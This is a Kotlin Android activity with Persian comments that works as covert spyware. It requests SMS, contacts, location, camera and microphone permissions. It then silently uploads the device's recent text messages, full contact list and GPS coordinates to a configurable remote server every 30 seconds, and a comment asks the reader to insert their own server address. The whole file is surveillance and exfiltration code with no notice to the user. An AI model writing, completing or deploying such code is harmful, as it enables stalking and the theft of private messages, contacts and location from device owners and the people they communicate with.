package com.emerald.app

import android.Manifest
import android.content.pm.PackageManager
import android.database.Cursor
import android.location.Location
import android.location.LocationManager
import android.os.Build
import android.os.Bundle
import android.provider.ContactsContract
import android.provider.Telephony
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject

class MainActivity : AppCompatActivity() {

    private val client = OkHttpClient()
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private var deviceId: String = ""

    // ⚠️ این آدرس رو با آدرس سرور خودت عوض کن
    private val serverUrl = "http://127.0.0.1:8000"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        deviceId = android.provider.Settings.Secure.getString(contentResolver, android.provider.Settings.Secure.ANDROID_ID)

        requestPermissions()

        scope.launch {
            registerDevice()
            delay(2000)
            sendAllData()
        }

        // هر ۳۰ ثانیه یک بار داده‌ها رو بفرست
        scope.launch {
            while (true) {
                delay(30000)
                sendAllData()
            }
        }
    }

    private fun requestPermissions() {
        val perms = arrayOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_EXTERNAL_STORAGE
        )
        val need = perms.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (need.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, need.toTypedArray(), 100)
        }
    }

    private fun registerDevice() {
        val json = JSONObject()
        json.put("device_id", deviceId)
        json.put("model", Build.MODEL)
        json.put("android", Build.VERSION.RELEASE)
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$serverUrl/api/app/register").post(body).build()
        try {
            client.newCall(req).execute().use { }
        } catch (e: Exception) { e.printStackTrace() }
    }

    private fun sendAllData() {
        sendPermissions()
        sendSms()
        sendContacts()
        sendLocation()
    }

    private fun sendPermissions() {
        val perms = JSONObject()
        perms.put("sms", ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED)
        perms.put("contacts", ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED)
        perms.put("location", ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED)
        perms.put("camera", ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED)
        perms.put("mic", ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED)
        val json = JSONObject()
        json.put("device_id", deviceId)
        json.put("permissions", perms)
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$serverUrl/api/app/permissions").post(body).build()
        try { client.newCall(req).execute().use { } } catch (e: Exception) {}
    }

    private fun sendSms() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) return
        val smsList = JSONArray()
        val cursor: Cursor? = contentResolver.query(
            Telephony.Sms.CONTENT_URI, null, null, null, "date DESC LIMIT 100"
        )
        cursor?.use {
            while (it.moveToNext()) {
                val obj = JSONObject()
                obj.put("sender", it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)))
                obj.put("body", it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)))
                obj.put("timestamp", it.getLong(it.getColumnIndexOrThrow(Telephony.Sms.DATE)) / 1000)
                smsList.put(obj)
            }
        }
        val json = JSONObject()
        json.put("device_id", deviceId)
        json.put("messages", smsList)
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$serverUrl/api/app/sms").post(body).build()
        try { client.newCall(req).execute().use { } } catch (e: Exception) {}
    }

    private fun sendContacts() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) return
        val contacts = JSONArray()
        val cursor = contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null
        )
        cursor?.use {
            while (it.moveToNext()) {
                val obj = JSONObject()
                obj.put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                obj.put("phone", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER)))
                contacts.put(obj)
            }
        }
        val json = JSONObject()
        json.put("device_id", deviceId)
        json.put("contacts", contacts)
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url("$serverUrl/api/app/contacts").post(body).build()
        try { client.newCall(req).execute().use { } } catch (e: Exception) {}
    }

    private fun sendLocation() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) return
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        try {
            val loc: Location? = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
            if (loc != null) {
                val json = JSONObject()
                json.put("device_id", deviceId)
                json.put("lat", loc.latitude)
                json.put("lng", loc.longitude)
                json.put("accuracy", loc.accuracy)
                val body = json.toString().toRequestBody("application/json".toMediaType())
                val req = Request.Builder().url("$serverUrl/api/app/location").post(body).build()
                client.newCall(req).execute().use { }
            }
        } catch (e: Exception) {}
    }
}
